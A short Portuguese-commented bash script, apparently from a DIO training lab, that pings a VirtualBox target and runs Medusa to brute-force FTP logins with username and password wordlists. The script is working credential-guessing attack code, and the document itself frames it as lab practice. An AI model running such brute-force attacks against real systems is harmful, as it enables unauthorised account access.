#!/bin/bash
# Script de automação e teste de conectividade para o desafio DIO

TARGET="192.168.56.102"
USERLIST="../wordlists/usuarios_comuns.txt"
PASSLIST="../wordlists/senhas_teste.txt"

echo "[*] Testando conectividade com o alvo $TARGET..."
if ping -c 1 "$TARGET" > /dev/null 2>&1; then
    echo "[+] Alvo online! Iniciando simulação..."
    
    echo "[*] Executando Medusa no módulo FTP..."
    medusa -h "$TARGET" -U "$USERLIST" -P "$PASSLIST" -M ftp -O medusa_ftp_results.txt
    
    echo "[+] Resultados salvos em medusa_ftp_results.txt"
else
    echo "[-] Alvo inacessível. Verifique as configurações de rede no VirtualBox."
fi
